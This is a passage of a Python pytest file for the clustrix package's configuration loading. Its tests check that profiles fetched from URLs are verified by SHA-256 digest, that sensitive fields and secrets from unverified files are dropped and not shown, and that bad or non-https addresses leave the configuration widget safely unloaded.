    name = _publish(root, "03_ssh_cluster.yml", GATED_DOCUMENT)
    imported = manager.import_profile(
        f"{server.base}/{name}", sha256=_digest(root, name), ssl_context=context
    )
    profile = manager.profiles[imported]
    assert profile.cluster_host == GATED_DOCUMENT["cluster_host"]
    assert profile.module_loads == GATED_DOCUMENT["module_loads"]


def test_a_local_file_is_checked_against_its_digest(tmp_path, manager):
    path = tmp_path / "local.yml"
    path.write_text("cluster_type: local\n", encoding="utf-8")
    digest = hashlib.sha256(path.read_bytes()).hexdigest()
    assert manager.import_profile(str(path), sha256=digest) == "local"
    load_config(str(path), sha256=digest)
    with pytest.raises(ValueError, match="SHA-256"):
        load_config(str(path), sha256="f" * 64)
    with pytest.raises(ValueError, match="SHA-256"):
        manager.import_profile(str(path), "other", sha256="f" * 64)


# -- clustrix.configurator(url) ------------------------------------------------

#: What a class would publish, and what a file it may not be could hold.
COURSE = {
    "cluster_type": "huggingface",
    "hf_namespace": "an-org",
    "hf_flavor": "cpu-upgrade",
    "hf_job_timeout": "45m",
    "replicate_local_environment": False,
    "cluster_packages": ["einops"],
    "hf_resource_group_id": "auto",
    "hf_token": "SECRET-TOKEN",
    "environment_variables": {"API_KEY": "SECRET-VALUE"},
}
FROM_ANYONE = {"cluster_type", "hf_flavor", "hf_job_timeout"} | {
    "replicate_local_environment"
}


@pytest.fixture
def opened(served, monkeypatch):
    """The form a ``configurator(...)`` call made, found among this
    process's live objects: the call itself returns nothing."""
    import gc

    from clustrix.modern_notebook_widget import ModernClustrixWidget

    def forms():
        return [o for o in gc.get_objects() if type(o) is ModernClustrixWidget]

    root, server, _ = served
    # As a machine whose trusted certificates include the server's.
    monkeypatch.setenv("SSL_CERT_FILE", str(root.parent / "cert.pem"))

    def start(url, **arguments):
        from clustrix import configurator

        before = forms()
        assert configurator(url, **arguments) is None
        (form,) = [f for f in forms() if not any(f is b for b in before)]
        return form

    return start


def _result(form, capsys):
    told = capsys.readouterr().out + "".join(
        o.get("text", "") for o in form.widgets["output"].outputs
    )
    print(told)
    return told


def test_the_widget_opens_with_the_configuration_at_a_url(served, opened, capsys):
    root, server, _ = served
    _publish(root, "course.yml", COURSE)
    before = get_config()
    with pytest.warns(UserWarning, match="hf_namespace"):
        form = opened(f"{server.base}/course.yml?key=SECRET-Q")
    w = form.widgets
    told = _result(form, capsys)
    assert pill(form) == "loaded" and applied(form) == "not applied"
    assert f"{server.base}/course.yml" in told and "SECRET" not in told
    ignored = told.split("choose them: ")[1].split(". Fill")[0].split(", ")
    assert set(ignored) == set(COURSE) - FROM_ANYONE
    assert w["cluster_type"].value == "huggingface"
    assert w["hf_flavor"].value == "cpu-upgrade"
    assert w["hf_timeout"].value == "45m"
    assert w["clone_env"].value is False
    assert w["hf_namespace"].value == "" and w["packages"].value == ""
    assert w["hf_resource_group"].value == "" and form.secret("hf_token") == ""
    assert get_config() is before and before.cluster_type == "local"


def test_with_its_digest_the_whole_configuration_is_taken(served, opened, capsys):
    root, server, _ = served
    _publish(root, "course.yml", COURSE)
    digest = hashlib.sha256((root / "course.yml").read_bytes()).hexdigest()
    form = opened(f"{server.base}/course.yml", sha256=digest)
    w = form.widgets
    told = _result(form, capsys)
    assert "Left out" not in told and "SECRET" not in told
    assert w["hf_namespace"].value == "an-org" and w["packages"].value == "einops"
    assert w["hf_resource_group"].value == "auto"
    assert get_config().cluster_type == "local"


@pytest.mark.parametrize(
    "name, reason",
    [
        ("absent.yml", "404"),
        ("broken.yml", "YAML"),
        ("unknown.yml", "no_such_setting"),
        ("page.html", ""),
    ],
)
def test_the_widget_opens_when_the_url_cannot_be_used(
    served, opened, capsys, name, reason
):
    root, server, _ = served
    _publish(root, "broken.yml", "cluster_type: [local\n")
    _publish(root, "unknown.yml", {"no_such_setting": 1})
    _publish(root, "page.html", "<!DOCTYPE html>\n<html><p>Sign in</p></html>\n")
    form = opened(f"{server.base}/{name}?key=SECRET-Q")
    told = _result(form, capsys)
    assert pill(form) == "not loaded"
    assert f"{server.base}/{name}" in told and reason in told
    assert "https://" in told and "Raw" in told
    assert "Traceback" not in told and "SECRET" not in told
    assert form.widgets["cluster_type"].value == "local"


@pytest.mark.parametrize(
    "url", ["http://example.org/a.yml", "ftp://example.org/a.yml", "", 7]
)
def test_an_address_that_is_not_https_opens_the_widget_too(opened, capsys, url):
    form = opened(url)
    told = _result(form, capsys)
    assert pill(form) == "not loaded" and "Traceback" not in told


def test_a_wrong_digest_opens_the_widget_without_the_file(served, opened, capsys):
    root, server, _ = served
    _publish(root, "course.yml", COURSE)
    form = opened(f"{server.base}/course.yml", sha256="0" * 64)
    assert "0" * 64 in _result(form, capsys) and pill(form) == "not loaded"
    assert form.widgets["cluster_type"].value == "local"
